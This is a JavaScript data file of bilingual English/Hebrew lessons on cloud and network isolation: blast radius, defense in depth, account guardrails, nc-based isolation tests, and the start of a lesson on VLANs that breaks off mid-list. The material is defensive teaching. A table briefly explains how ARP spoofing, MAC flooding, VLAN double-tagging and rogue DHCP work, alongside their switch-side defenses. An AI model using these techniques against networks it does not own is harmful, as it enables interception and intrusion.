window.INFRA = window.INFRA || { lessons: [], glossary: [], scenarios: [] };
INFRA.paths = INFRA.paths || [];

/* Network isolation, layer by layer: a guided series (iso-0 .. iso-8).
   Every lesson ends with "Prove it": a command that must FAIL (blocked) and one that must SUCCEED (allowed). */
(function () {
  const T = (en, he) => ({ en, he });

  // ------------------------------------------------------------------ iso-0: the map
  INFRA.lessons.push({
    id: "iso-0-map",
    track: "networking",
    order: 140,
    icon: "🗺️",
    level: 2,
    minutes: 12,
    title: T("Isolation step 0: the map (blast radius, layers, defense in depth)", "בידוד שלב 0: המפה (blast radius, שכבות, defense in depth)"),
    tldr: T(
      "Isolation means deciding, for every pair of things, whether a packet may pass, and enforcing that at several independent layers (L2, L3, L4, cluster, L7/identity, data), so one mistake never opens everything. This series walks the layers one by one, and each step ends with a test that must fail.",
      "בידוד זה להחליט, לכל זוג רכיבים, אם packet מורשה לעבור, ולאכוף את זה בכמה שכבות בלתי תלויות (L2, L3, L4, cluster, L7 וזהות, data), כך שטעות אחת לא פותחת הכול. הסדרה הזו עוברת על השכבות אחת אחת, וכל שלב נגמר בבדיקה שחייבת להיכשל."
    ),
    analogy: T(
      "Think of an airport. The fence around the airfield is the account boundary. Terminals are VPCs. Gates that only open for one flight are subnets and route tables. The passport check is the firewall (L4). The boarding-pass scan that checks your name against this exact flight is L7 and identity. And the locked cockpit door is data-level encryption: even if you got onto the plane, you still can't fly it. Security people never trust one of these alone.",
      "תחשוב על שדה תעופה. הגדר מסביב למסלולים היא גבול ה-account. הטרמינלים הם VPC-ים. שערים שנפתחים רק לטיסה אחת הם subnets ו-route tables. ביקורת הדרכונים היא ה-firewall (L4). סריקת כרטיס העלייה למטוס, שבודקת את השם שלך מול הטיסה הספציפית הזו, היא L7 וזהות. ודלת תא הטייס הנעולה היא הצפנה ברמת ה-data: גם אם עלית למטוס, אתה עדיין לא יכול להטיס אותו. אנשי אבטחה אף פעם לא סומכים רק על אחד מהם."
    ),
    sections: [
      {
        h: T("Why isolate: blast radius, not perfection", "למה לבודד: blast radius, לא שלמות"),
        body: T(
          `<p>The goal of isolation is not "nobody ever gets in". It is: <strong>when something gets in, it reaches as little as possible</strong>. That reach is the <strong>blast radius</strong>. Assume one thing will be compromised (a vulnerable library, a leaked key, an SSRF bug) and ask: from that foothold, what can the attacker open a TCP connection to?</p>
<ul>
<li><strong>Flat network</strong>: a hacked marketing WordPress box can open <code>5432</code> on the payments database. Blast radius = everything.</li>
<li><strong>Segmented network</strong>: the same box sits in a subnet with no route to the data tier, its security group allows nothing outbound except 443 to a proxy. Blast radius = one box.</li>
</ul>
<p>Isolation also protects you from yourselves: a staging load test that points at the prod DB by mistake, a dev script that deletes the wrong bucket. If staging physically cannot reach prod, that whole class of incident disappears.</p>
<blockquote>💡 Real world: in the 2013 Target breach, attackers entered with an HVAC contractor's credentials and moved from the vendor network to point-of-sale terminals, stealing about 40 million cards. Nothing stopped the vendor zone from reaching the payment zone. That is a blast-radius failure, not an authentication failure.</blockquote>`,
          `<p>המטרה של בידוד היא לא "אף אחד אף פעם לא ייכנס". המטרה היא: <strong>כשמשהו כן נכנס, הוא מגיע לכמה שפחות</strong>. הטווח הזה נקרא <strong>blast radius</strong>. תניח שמשהו אחד ייפרץ (ספרייה פגיעה, מפתח שדלף, באג SSRF) ותשאל: מנקודת האחיזה הזו, לאן התוקף יכול לפתוח חיבור TCP?</p>
<ul>
<li><strong>רשת שטוחה</strong>: שרת WordPress פרוץ של השיווק יכול לפתוח את <code>5432</code> על ה-DB של התשלומים. ה-blast radius הוא הכול.</li>
<li><strong>רשת מחולקת</strong>: אותו שרת יושב ב-subnet בלי route לשכבת ה-data, וה-security group שלו לא מרשה שום יציאה חוץ מ-443 ל-proxy. ה-blast radius הוא שרת אחד.</li>
</ul>
<p>בידוד גם מגן עליך מעצמך: בדיקת עומס של staging שמכוונת בטעות ל-DB של prod, סקריפט dev שמוחק את ה-bucket הלא נכון. אם staging פיזית לא יכול להגיע ל-prod, כל סוג התקלות הזה נעלם.</p>
<blockquote>💡 מהשטח: בפריצה ל-Target ב-2013 התוקפים נכנסו עם ה-credentials של קבלן מיזוג אוויר, ועברו מרשת הספקים למסופי הקופה. בסוף נגנבו כ-40 מיליון כרטיסי אשראי. שום דבר לא מנע מאזור הספקים להגיע לאזור התשלומים. זה כשל של blast radius, לא של אימות.</blockquote>`
        )
      },
      {
        h: T("The layers, and what each one can actually see", "השכבות, ומה כל אחת באמת רואה"),
        body: T(
          `<p>Each layer makes its decision from different information. That is exactly why stacking them works: a mistake in one is caught by another that looks at different fields.</p>
<table>
<tr><th>Layer</th><th>Decides on</th><th>Typical tools</th><th>Series step</th></tr>
<tr><td>Account / project</td><td>who owns the resource at all</td><td>AWS accounts + SCPs, Azure subscriptions, GCP projects</td><td>0 (this lesson)</td></tr>
<tr><td>L2 (data link)</td><td>MAC address, VLAN tag, broadcast domain</td><td>VLANs, private VLANs, VXLAN overlays</td><td>1</td></tr>
<tr><td>L3 (network)</td><td>IP address, is there a route at all</td><td>VPC/VNet, subnets, route tables, NAT, peering, TGW</td><td>2</td></tr>
<tr><td>L4 (transport)</td><td>IP + protocol + port, connection state</td><td>security groups, NACLs, NSGs, nftables</td><td>3</td></tr>
<tr><td>Cluster</td><td>Pod labels and namespaces</td><td>Kubernetes NetworkPolicy, Calico, Cilium</td><td>4</td></tr>
<tr><td>Private access</td><td>which private IP a cloud service answers on</td><td>PrivateLink, Private Endpoint, PSC, private DNS</td><td>5</td></tr>
<tr><td>L7 + identity</td><td>HTTP method, path, headers, workload/user identity</td><td>WAF, API gateway, mTLS, Istio AuthorizationPolicy, IAP</td><td>6</td></tr>
<tr><td>Egress</td><td>destination domain, DNS name</td><td>egress proxy, AWS Network Firewall, DNS firewall</td><td>7</td></tr>
<tr><td>Data</td><td>who holds the key</td><td>KMS, encryption at rest, row-level security</td><td>(see related lessons)</td></tr>
</table>
<p>Lower layers are <strong>cheap and blunt</strong> (no route = no packet, enforced by the cloud fabric, impossible to bypass from inside a VM). Higher layers are <strong>precise and expensive</strong> (an HTTP policy knows that <code>GET /balance</code> is fine but <code>POST /transfer</code> is not, but needs a proxy that parses every request). Good designs use both: blunt walls for big zones, precise checks for individual calls.</p>`,
          `<p>כל שכבה מקבלת את ההחלטה שלה על סמך מידע אחר. בדיוק בגלל זה ערימה של שכבות עובדת: טעות באחת נתפסת על ידי שכבה אחרת שמסתכלת על שדות אחרים.</p>
<table>
<tr><th>שכבה</th><th>מחליטה לפי</th><th>כלים נפוצים</th><th>שלב בסדרה</th></tr>
<tr><td>Account / project</td><td>מי בכלל הבעלים של המשאב</td><td>AWS accounts עם SCPs, Azure subscriptions, GCP projects</td><td>0 (השיעור הזה)</td></tr>
<tr><td>L2 (שכבת הקו)</td><td>כתובת MAC, תג VLAN, broadcast domain</td><td>VLANs, private VLANs, VXLAN overlays</td><td>1</td></tr>
<tr><td>L3 (שכבת הרשת)</td><td>כתובת IP, האם יש route בכלל</td><td>VPC/VNet, subnets, route tables, NAT, peering, TGW</td><td>2</td></tr>
<tr><td>L4 (שכבת התעבורה)</td><td>IP, פרוטוקול, port ומצב החיבור</td><td>security groups, NACLs, NSGs, nftables</td><td>3</td></tr>
<tr><td>Cluster</td><td>labels של Pod-ים ו-namespaces</td><td>Kubernetes NetworkPolicy, Calico, Cilium</td><td>4</td></tr>
<tr><td>גישה פרטית</td><td>על איזה IP פרטי שירות הענן עונה</td><td>PrivateLink, Private Endpoint, PSC, private DNS</td><td>5</td></tr>
<tr><td>L7 וזהות</td><td>HTTP method, path, headers, זהות של workload או משתמש</td><td>WAF, API gateway, mTLS, Istio AuthorizationPolicy, IAP</td><td>6</td></tr>
<tr><td>Egress</td><td>domain היעד, שם ה-DNS</td><td>egress proxy, AWS Network Firewall, DNS firewall</td><td>7</td></tr>
<tr><td>Data</td><td>למי יש את המפתח</td><td>KMS, הצפנה at rest, row-level security</td><td>(בשיעורים הקשורים)</td></tr>
</table>
<p>השכבות הנמוכות <strong>זולות וגסות</strong> (אין route = אין packet, נאכף על ידי ה-fabric של הענן, ואי אפשר לעקוף את זה מתוך VM). השכבות הגבוהות <strong>מדויקות ויקרות</strong> (policy של HTTP יודע ש-<code>GET /balance</code> בסדר ו-<code>POST /transfer</code> לא, אבל צריך proxy שמפרסר כל בקשה). תכנון טוב משתמש בשתיהן: קירות גסים לאזורים גדולים, ובדיקות מדויקות לקריאות בודדות.</p>`
        )
      },
      {
        h: T("Defense in depth and default deny", "Defense in depth ו-default deny"),
        body: T(
          `<p>Two rules run through the whole series:</p>
<ol>
<li><strong>Default deny.</strong> Start from "nothing talks to anything", then add explicit allows. The opposite ("allow all, block the bad stuff") fails silently: every new service is exposed until someone remembers to block it. Concretely: a custom AWS NACL denies all until you add rules, a Kubernetes namespace with <code>podSelector: {}</code> and no rules denies all, an Istio <code>AuthorizationPolicy</code> with an empty spec allows nothing.</li>
<li><strong>Independent layers.</strong> Two walls only help if one mistake can't remove both. A security group and a NetworkPolicy written by the same Terraform module from the same variable are <em>one</em> wall, not two. A route table owned by the network team plus an SG owned by the app team are two.</li>
</ol>
<p>Write down the <strong>intended flows</strong> before touching any config. A small table is enough:</p>
<pre>from            to              port   why
internet        alb             443    users
alb             web (app tier)  8080   http
web             orders-api      8443   internal API, mTLS
orders-api      postgres        5432   data
orders-api      api.stripe.com  443    payments (egress allowlist)
everything else                        DENY</pre>
<p>That table is your <strong>connectivity matrix</strong>. Every step of this series implements part of it, and the last step (8) turns it into automated tests.</p>
<blockquote>⚠️ Production tip: if you can't write this table for a system, you are not ready to add default-deny to it. Turn on flow logs first (step 8), collect a week of real traffic, and build the table from evidence.</blockquote>`,
          `<p>שני כללים עוברים לאורך כל הסדרה:</p>
<ol>
<li><strong>Default deny.</strong> מתחילים מ"שום דבר לא מדבר עם שום דבר", ואז מוסיפים allows מפורשים. ההפך ("לאפשר הכול ולחסום את הרע") נכשל בשקט: כל שירות חדש חשוף עד שמישהו נזכר לחסום אותו. בפועל: NACL מותאם ב-AWS חוסם הכול עד שמוסיפים חוקים, namespace ב-Kubernetes עם <code>podSelector: {}</code> ובלי חוקים חוסם הכול, ו-<code>AuthorizationPolicy</code> של Istio עם spec ריק לא מרשה כלום.</li>
<li><strong>שכבות בלתי תלויות.</strong> שני קירות עוזרים רק אם טעות אחת לא יכולה להפיל את שניהם. Security group ו-NetworkPolicy שנכתבים מאותו מודול Terraform ומאותו משתנה הם קיר <em>אחד</em>, לא שניים. Route table שצוות הרשת מחזיק ו-SG שצוות האפליקציה מחזיק הם שניים.</li>
</ol>
<p>תכתוב את <strong>הזרימות המתוכננות</strong> לפני שאתה נוגע בקונפיגורציה. טבלה קטנה מספיקה:</p>
<pre>from            to              port   why
internet        alb             443    users
alb             web (app tier)  8080   http
web             orders-api      8443   internal API, mTLS
orders-api      postgres        5432   data
orders-api      api.stripe.com  443    payments (egress allowlist)
everything else                        DENY</pre>
<p>הטבלה הזו היא ה-<strong>connectivity matrix</strong> שלך. כל שלב בסדרה מממש חלק ממנה, והשלב האחרון (8) הופך אותה לבדיקות אוטומטיות.</p>
<blockquote>⚠️ טיפ לפרודקשן: אם אתה לא מסוגל לכתוב את הטבלה הזו למערכת, אתה עוד לא מוכן להוסיף לה default deny. קודם תדליק flow logs (שלב 8), תאסוף שבוע של תעבורה אמיתית, ותבנה את הטבלה מראיות.</blockquote>`
        )
      },
      {
        h: T("The account boundary: the wall above all walls", "גבול ה-account: הקיר שמעל כל הקירות"),
        body: T(
          `<p>Before any packet rule, decide <strong>where resources live</strong>. A separate AWS account, Azure subscription or GCP project per environment (prod, staging, dev) and per sensitive domain (payments, logging, security tooling) gives you separate IAM, separate networks with no route between them by default, separate quotas and a separate bill.</p>
<p>On top, org-level guardrails that nobody inside the account can override:</p>
<pre>// AWS SCP: workload accounts may never attach an Internet Gateway
{ "Version": "2012-10-17",
  "Statement": [{ "Effect": "Deny",
    "Action": ["ec2:AttachInternetGateway", "ec2:CreateVpcPeeringConnection"],
    "Resource": "*",
    "Condition": { "ArnNotLike": {
      "aws:PrincipalArn": "arn:aws:iam::*:role/NetworkAdmin" } } }] }</pre>
<p>This is the "cheapest hard wall": creating an account is free, and it removes whole categories of mistakes. The lesson <code>plan-environments-namespaces</code> covers how to choose the layout; this series assumes you already have it and goes down into the network.</p>
<p><strong>How to read the rest of the series:</strong> each step has the same shape: the idea, the real config, the common mistakes, and a final section called <strong>Prove it</strong> with one command that must be <em>blocked</em> and one that must be <em>allowed</em>. A wall you haven't seen block something is a rumor.</p>`,
          `<p>לפני כל חוק על packets, מחליטים <strong>איפה המשאבים גרים</strong>. AWS account, Azure subscription או GCP project נפרדים לכל סביבה (prod, staging, dev) ולכל domain רגיש (payments, logging, כלי אבטחה) נותנים לך IAM נפרד, רשתות נפרדות בלי route ביניהן כברירת מחדל, quotas נפרדות וחשבונית נפרדת.</p>
<p>ומעל זה, מעקות ברמת ה-org שאף אחד בתוך ה-account לא יכול לעקוף:</p>
<pre>// AWS SCP: workload accounts may never attach an Internet Gateway
{ "Version": "2012-10-17",
  "Statement": [{ "Effect": "Deny",
    "Action": ["ec2:AttachInternetGateway", "ec2:CreateVpcPeeringConnection"],
    "Resource": "*",
    "Condition": { "ArnNotLike": {
      "aws:PrincipalArn": "arn:aws:iam::*:role/NetworkAdmin" } } }] }</pre>
<p>זה "הקיר הקשיח הכי זול": פתיחת account לא עולה כסף, והיא מעלימה קטגוריות שלמות של טעויות. השיעור <code>plan-environments-namespaces</code> מסביר איך לבחור את המבנה; הסדרה הזו מניחה שהוא כבר קיים, ויורדת לתוך הרשת.</p>
<p><strong>איך לקרוא את המשך הסדרה:</strong> לכל שלב אותו מבנה: הרעיון, הקונפיגורציה האמיתית, הטעויות הנפוצות, ופרק אחרון בשם <strong>להוכיח שזה עובד</strong> עם פקודה אחת שחייבת להיחסם ואחת שחייבת לעבור. קיר שלא ראית חוסם משהו הוא שמועה.</p>`
        )
      },
      {
        h: T("Prove it: your first isolation test", "להוכיח שזה עובד: בדיקת הבידוד הראשונה שלך"),
        body: T(
          `<p>Before changing anything, measure today's blast radius. From a dev or staging machine, try to reach prod:</p>
<pre># from a staging pod or VM
$ nc -zv -w 3 prod-db.internal.example.com 5432
nc: connect to prod-db.internal.example.com port 5432 (tcp) timed out: Operation now in progress
# GOOD: no route / dropped. A "succeeded!" here is a finding.

$ getent hosts prod-db.internal.example.com
# even better: staging can't even resolve prod names (separate private DNS zones)</pre>
<p>Read the result type carefully, it tells you <em>which</em> layer said no:</p>
<table>
<tr><th>What you see</th><th>Usually means</th></tr>
<tr><td><code>timed out</code></td><td>packet silently dropped: no route, SG/NACL/NetworkPolicy drop</td></tr>
<tr><td><code>Connection refused</code></td><td>the packet arrived, nothing listens (or a host firewall REJECT) - the network is <em>open</em></td></tr>
<tr><td><code>Name or service not known</code></td><td>DNS isolation: the name doesn't exist from here</td></tr>
<tr><td>HTTP <code>403</code> with a policy message</td><td>L7 / identity layer denied it (step 6)</td></tr>
</table>
<blockquote>⚠️ "Connection refused" is <strong>not</strong> a pass. It proves the network path exists; only the service happened to be down. Isolation tests should expect a timeout or an explicit policy denial.</blockquote>`,
          `<p>לפני שמשנים משהו, מודדים את ה-blast radius של היום. ממכונת dev או staging, תנסה להגיע ל-prod:</p>
<pre># from a staging pod or VM
$ nc -zv -w 3 prod-db.internal.example.com 5432
nc: connect to prod-db.internal.example.com port 5432 (tcp) timed out: Operation now in progress
# GOOD: no route / dropped. A "succeeded!" here is a finding.

$ getent hosts prod-db.internal.example.com
# even better: staging can't even resolve prod names (separate private DNS zones)</pre>
<p>תקרא בעיון את סוג התוצאה, היא אומרת לך <em>איזו</em> שכבה אמרה לא:</p>
<table>
<tr><th>מה אתה רואה</th><th>בדרך כלל אומר</th></tr>
<tr><td><code>timed out</code></td><td>ה-packet נזרק בשקט: אין route, או drop של SG, NACL או NetworkPolicy</td></tr>
<tr><td><code>Connection refused</code></td><td>ה-packet הגיע ואף אחד לא מאזין (או REJECT של firewall על המכונה). הרשת <em>פתוחה</em></td></tr>
<tr><td><code>Name or service not known</code></td><td>בידוד DNS: השם לא קיים מהמקום הזה</td></tr>
<tr><td>HTTP <code>403</code> עם הודעת policy</td><td>שכבת L7 או הזהות דחתה (שלב 6)</td></tr>
</table>
<blockquote>⚠️ <code>Connection refused</code> הוא <strong>לא</strong> מעבר של הבדיקה. הוא מוכיח שהמסלול ברשת קיים, ורק במקרה השירות היה למטה. בדיקות בידוד צריכות לצפות ל-timeout או לדחייה מפורשת של policy.</blockquote>`
        )
      }
    ],
    diagram: `            account / org boundary (SCPs)
  +--------------------------------------------------------+
  |  VPC (L3: routes)                                       |
  |   +-- public subnet ---+   +-- app subnet ---+          |
  |   | ALB  [SG: 443 in]  |-->| pods [NetPol]   |--mTLS--> |  L7/identity
  |   +--------------------+   +--------|--------+          |
  |                                     | SG: 5432 from app  |  L4
  |                            +-- data subnet (no NAT) --+ |
  |                            | postgres (KMS-encrypted) | |  data
  |                            +--------------------------+ |
  |   egress: app -> proxy allowlist -> NAT -> internet      |
  +--------------------------------------------------------+
  test each arrow: allowed must pass, everything else must time out`,
    handsOn: [
      { cmd: "nc -zv -w 3 <prod-db-host> 5432", what: T("From a staging host: the connection must time out. If it succeeds, staging can reach prod and your blast radius is the whole company.", "ממכונת staging: החיבור חייב להיגמר ב-timeout. אם הוא מצליח, staging מגיע ל-prod וה-blast radius שלך הוא כל החברה.") },
      { cmd: "aws organizations list-policies --filter SERVICE_CONTROL_POLICY --query 'Policies[].Name'", what: T("List the org-level guardrails (SCPs). No custom SCPs usually means every account admin can open anything.", "להציג את המעקות ברמת ה-org (SCPs). אין SCPs מותאמים בדרך כלל אומר שכל admin של account יכול לפתוח הכול.") },
      { cmd: "aws ec2 describe-vpcs --query 'Vpcs[].[VpcId,CidrBlock,IsDefault]' --output table", what: T("Inventory the VPCs in an account. A default VPC still in use in prod is a classic audit finding: every subnet in it is public.", "מלאי של ה-VPC-ים ב-account. Default VPC שעדיין בשימוש ב-prod הוא ממצא audit קלאסי: כל subnet בו ציבורי.") }
    ],
    mnemonic: T(
      "\"Assume breach, shrink the blast\": every wall answers one question, \"from here, what can I reach?\" And: \"refused is open, timeout is closed\".",
      "\"תניח פריצה, תקטין את הפיצוץ\": כל קיר עונה על שאלה אחת, \"מכאן, לאן אני מגיע?\". ובנוסף: \"refused זה פתוח, timeout זה סגור\"."
    ),
    pitfalls: [
      T("Counting two controls generated from the same variable as two layers. If one typo opens both, it's one wall.", "לספור שתי בקרות שנוצרות מאותו משתנה כשתי שכבות. אם typo אחד פותח את שתיהן, זה קיר אחד."),
      T("Treating 'Connection refused' as proof of isolation. It proves the path is open.", "להתייחס ל-'Connection refused' כהוכחה לבידוד. הוא מוכיח שהמסלול פתוח."),
      T("Starting with default-deny before knowing the real flows. You'll break production and the team will roll the whole idea back.", "להתחיל עם default deny לפני שיודעים מה הזרימות האמיתיות. תשבור את פרודקשן, והצוות יעשה rollback לכל הרעיון."),
      T("Sharing one account between prod and dev 'temporarily'. Temporary network shortcuts tend to live for years.", "לחלוק account אחד בין prod ל-dev 'זמנית'. קיצורי דרך זמניים ברשת נוטים לחיות שנים.")
    ],
    interview: [
      {
        q: T("What is blast radius and how do you reduce it in a cloud network?", "מה זה blast radius ואיך מקטינים אותו ברשת בענן?"),
        a: T("It's how much an attacker or a bad change can reach from one compromised point. You reduce it in layers: separate accounts per environment, VPCs with no default routes between them, private subnets for data, security groups referencing each other instead of CIDRs, default-deny NetworkPolicy in clusters, egress allowlists and identity-based L7 policy. Then you test each wall from the 'wrong side'.", "זה כמה תוקף או שינוי שגוי יכולים להגיע מנקודה פרוצה אחת. מקטינים בשכבות: accounts נפרדים לכל סביבה, VPC-ים בלי routes ביניהם כברירת מחדל, subnets פרטיים ל-data, security groups שמפנים אחד לשני במקום ל-CIDRs, NetworkPolicy של default deny ב-clusters, allowlists ל-egress ו-policy מבוסס זהות ב-L7. ואז בודקים כל קיר מ'הצד הלא נכון'.")
      },
      {
        q: T("Why isn't one strong firewall enough?", "למה firewall אחד חזק לא מספיק?"),
        a: T("Because it's a single point of misconfiguration and it only sees what passes through it. East-west traffic inside a zone never crosses it, and one bad rule opens everything behind it. Independent layers that look at different data (routes, ports, labels, identity) mean one mistake is caught by another.", "כי זו נקודת כשל אחת לקונפיגורציה, והוא רואה רק מה שעובר דרכו. תעבורת east-west בתוך אזור אף פעם לא חוצה אותו, וחוק שגוי אחד פותח את כל מה שמאחוריו. שכבות בלתי תלויות שמסתכלות על מידע שונה (routes, ports, labels, זהות) אומרות שטעות אחת נתפסת על ידי שכבה אחרת.")
      }
    ],
    quiz: [
      {
        q: T("From a staging pod, nc to the prod DB returns 'Connection refused'. What does it tell you?", "מ-Pod ב-staging, הרצת nc ל-DB של prod מחזירה 'Connection refused'. מה זה אומר?"),
        options: [
          T("Isolation works: the connection was refused", "הבידוד עובד: החיבור נדחה"),
          T("The network path from staging to prod is open; only nothing listened on that port", "המסלול ברשת מ-staging ל-prod פתוח; רק שאף אחד לא האזין על ה-port הזה"),
          T("DNS isolation is working", "בידוד ה-DNS עובד"),
          T("An L7 policy denied it", "Policy של L7 דחה את זה")
        ],
        answer: 1,
        explain: T("Refused means a TCP RST came back from the destination host, so packets reached it. A real network block usually shows up as a timeout.", "Refused אומר ש-TCP RST חזר ממכונת היעד, כלומר ה-packets הגיעו אליה. חסימה אמיתית ברשת בדרך כלל נראית כמו timeout.")
      },
      {
        q: T("Which layer is the cheapest hard boundary with separate IAM, network and billing?", "איזו שכבה היא הגבול הקשיח הזול ביותר, עם IAM, רשת וחיוב נפרדים?"),
        options: [T("A Kubernetes namespace", "namespace ב-Kubernetes"), T("A security group", "security group"), T("A separate cloud account / subscription / project", "account, subscription או project נפרד בענן"), T("A VLAN", "VLAN")],
        answer: 2,
        explain: T("Accounts separate everything at once and are free to create. Namespaces and SGs live inside an account and share its IAM.", "Accounts מפרידים הכול בבת אחת ופתיחה שלהם בחינם. Namespaces ו-SGs חיים בתוך account וחולקים את ה-IAM שלו.")
      },
      {
        q: T("Your SG and your NetworkPolicy are both rendered from the same Terraform variable `allowed_cidrs`. How many independent walls do you have?", "ה-SG וה-NetworkPolicy שלך נוצרים שניהם מאותו משתנה Terraform בשם `allowed_cidrs`. כמה קירות בלתי תלויים יש לך?"),
        options: [T("Two", "שניים"), T("Effectively one: one bad value opens both", "למעשה אחד: ערך שגוי אחד פותח את שניהם"), T("Zero", "אפס"), T("Three, counting Terraform", "שלושה, אם סופרים את Terraform")],
        answer: 1,
        explain: T("Defense in depth needs failure independence. A shared source of truth for both means a single mistake defeats both.", "Defense in depth דורש שהכשלים יהיו בלתי תלויים. מקור אמת משותף לשניהם אומר שטעות אחת מפילה את שניהם.")
      }
    ],
    related: ["net-isolation", "pr-network-isolation-deep", "plan-environments-namespaces", "net-osi-tcpip", "iso-1-l2"]
  });

  // ------------------------------------------------------------------ iso-1: L2
  INFRA.lessons.push({
    id: "iso-1-l2",
    track: "networking",
    order: 141,
    icon: "🔌",
    level: 2,
    minutes: 13,
    title: T("Isolation step 1: L2 (VLANs, private VLANs, ARP spoofing, VXLAN)", "בידוד שלב 1: L2 (VLANs, private VLANs, ARP spoofing, VXLAN)"),
    tldr: T(
      "At L2 two machines are 'neighbors' if they share a broadcast domain: they can ARP for each other and talk without any router or firewall in between. VLANs split one switch into many broadcast domains, private VLANs isolate ports inside one VLAN, and clouds and Kubernetes rebuild L2 virtually with VXLAN, which is why in AWS you can't even ARP-spoof.",
      "ב-L2 שתי מכונות הן 'שכנות' אם הן חולקות broadcast domain: הן יכולות לשלוח ARP אחת לשנייה ולדבר בלי router או firewall באמצע. VLANs מחלקים switch אחד להרבה broadcast domains, private VLANs מבודדים ports בתוך VLAN אחד, וענן ו-Kubernetes בונים L2 מחדש בצורה וירטואלית עם VXLAN. בגלל זה ב-AWS אתה אפילו לא יכול לעשות ARP spoofing."
    ),
    analogy: T(
      "A broadcast domain is one open-plan office: anyone can shout a question ('who has 10.0.0.5?') and everyone hears it. A VLAN puts up glass walls so the office becomes several rooms sharing one building. A private VLAN is a room where every desk has its own soundproof booth and can only talk to the door (the router). ARP spoofing is someone shouting 'I'm 10.0.0.1, give me your mail!' in an open-plan office.",
      "Broadcast domain הוא משרד open space אחד: כל אחד יכול לצעוק שאלה ('למי יש את 10.0.0.5?') וכולם שומעים. VLAN מקים קירות זכוכית, כך שהמשרד הופך לכמה חדרים באותו בניין. Private VLAN הוא חדר שבו לכל שולחן יש תא אטום משלו, והוא יכול לדבר רק עם הדלת (ה-router). ARP spoofing זה מישהו שצועק 'אני 10.0.0.1, תביאו לי את הדואר שלכם!' באמצע ה-open space."
    ),
    sections: [
      {
        h: T("Broadcast domains: who are your neighbors?", "Broadcast domains: מי השכנים שלך?"),
        body: T(
          `<p>At L2 frames are delivered by <strong>MAC address</strong>. To send to an IP in its own subnet, a host first broadcasts an ARP request ("who has 10.0.1.20? tell 10.0.1.10") to <code>ff:ff:ff:ff:ff:ff</code>. Every host in the same <strong>broadcast domain</strong> receives it. Then the frame goes straight from switch port to switch port: <strong>no router, no firewall, nothing in the middle</strong>.</p>
<p>That's the isolation problem: two servers on the same L2 segment can always talk directly, whatever your central firewall says, because their traffic never reaches it. In an on-prem flat network with 2,000 hosts in one VLAN, one infected laptop can scan and ARP-poison all 2,000.</p>
<pre>$ ip neigh show                 # the ARP cache: your L2 neighbors
10.0.1.1  dev eth0 lladdr 0a:1b:2c:3d:4e:5f REACHABLE
10.0.1.20 dev eth0 lladdr 0a:9f:8e:7d:6c:5b STALE

$ sudo tcpdump -ni eth0 arp
ARP, Request who-has 10.0.1.20 tell 10.0.1.10, length 28
ARP, Reply 10.0.1.20 is-at 0a:9f:8e:7d:6c:5b, length 28</pre>
<p>Rule of thumb: <strong>one broadcast domain = one trust zone</strong>. If two things shouldn't trust each other, they shouldn't share L2.</p>`,
          `<p>ב-L2 מסגרות (frames) נשלחות לפי <strong>כתובת MAC</strong>. כדי לשלוח ל-IP באותו subnet, המכונה קודם שולחת ARP request ב-broadcast ("למי יש את 10.0.1.20? תגיד ל-10.0.1.10") לכתובת <code>ff:ff:ff:ff:ff:ff</code>. כל מכונה באותו <strong>broadcast domain</strong> מקבלת אותו. ואז ה-frame עובר ישר מ-port ל-port ב-switch: <strong>בלי router, בלי firewall, בלי שום דבר באמצע</strong>.</p>
<p>זו בעיית הבידוד: שני שרתים באותו סגמנט L2 תמיד יכולים לדבר ישירות, לא משנה מה ה-firewall המרכזי אומר, כי התעבורה שלהם אף פעם לא מגיעה אליו. ברשת on-prem שטוחה עם 2,000 מכונות ב-VLAN אחד, לפטופ נגוע אחד יכול לסרוק ולהרעיל ב-ARP את כל ה-2,000.</p>
<pre>$ ip neigh show                 # the ARP cache: your L2 neighbors
10.0.1.1  dev eth0 lladdr 0a:1b:2c:3d:4e:5f REACHABLE
10.0.1.20 dev eth0 lladdr 0a:9f:8e:7d:6c:5b STALE

$ sudo tcpdump -ni eth0 arp
ARP, Request who-has 10.0.1.20 tell 10.0.1.10, length 28
ARP, Reply 10.0.1.20 is-at 0a:9f:8e:7d:6c:5b, length 28</pre>
<p>כלל אצבע: <strong>broadcast domain אחד = אזור אמון אחד</strong>. אם שני רכיבים לא אמורים לסמוך זה על זה, הם לא אמורים לחלוק L2.</p>`
        )
      },
      {
        h: T("VLANs and private VLANs", "VLANs ו-private VLANs"),
        body: T(
          `<p>A <strong>VLAN</strong> (IEEE 802.1Q) adds a 4-byte tag with a 12-bit VLAN ID to each frame, so one physical switch behaves like up to <strong>4,094</strong> separate switches. Hosts in VLAN 10 and VLAN 20 cannot exchange frames; to talk, traffic must go up to a router or firewall (L3), which is exactly where you want to inspect it.</p>
<ul>
<li><strong>Access port</strong>: belongs to one VLAN, frames untagged (a server or laptop).</li>
<li><strong>Trunk port</strong>: carries many VLANs, frames tagged (switch to switch, switch to hypervisor).</li>
</ul>
<p><strong>Private VLANs</strong> (RFC 5517) isolate hosts <em>inside</em> one VLAN and one subnet. Ports are <em>promiscuous</em> (the gateway, talks to all), <em>isolated</em> (talks only to promiscuous ports) or <em>community</em> (talks to its community and to promiscuous). Hosting providers use them so 200 customer servers can share one /24 without seeing each other.</p>
<p>Classic L2 attacks and their switch-side defenses:</p>
<table>
<tr><th>Attack</th><th>How</th><th>Defense</th></tr>
<tr><td>ARP spoofing</td><td>send fake "10.0.1.1 is-at &lt;my MAC&gt;" replies to become man-in-the-middle</td><td>Dynamic ARP Inspection + DHCP snooping</td></tr>
<tr><td>MAC flooding</td><td>fill the switch CAM table so it floods all frames like a hub</td><td>port security: max N MACs per port</td></tr>
<tr><td>VLAN hopping (double tagging)</td><td>send frames with two 802.1Q tags on the native VLAN</td><td>don't use VLAN 1 / native VLAN for hosts, tag the native VLAN</td></tr>
<tr><td>Rogue DHCP</td><td>hand out yourself as the default gateway</td><td>DHCP snooping (trusted ports only)</td></tr>
</table>
<blockquote>⚠️ MAC filtering alone is not a security control: MAC addresses are trivially changed with <code>ip link set dev eth0 address ...</code>. Use it only together with 802.1X port authentication.</blockquote>`,
          `<p><strong>VLAN</strong> (IEEE 802.1Q) מוסיף לכל frame תג של 4 bytes עם VLAN ID של 12 bits, כך ש-switch פיזי אחד מתנהג כמו עד <strong>4,094</strong> switches נפרדים. מכונות ב-VLAN 10 וב-VLAN 20 לא יכולות להעביר frames אחת לשנייה; כדי לדבר, התעבורה חייבת לעלות ל-router או ל-firewall (L3), ובדיוק שם אתה רוצה לבדוק אותה.</p>
<ul>
<li><strong>Access port</strong>: שייך ל-VLAN אחד, ה-frames בלי תג (שרת או לפטופ).</li>
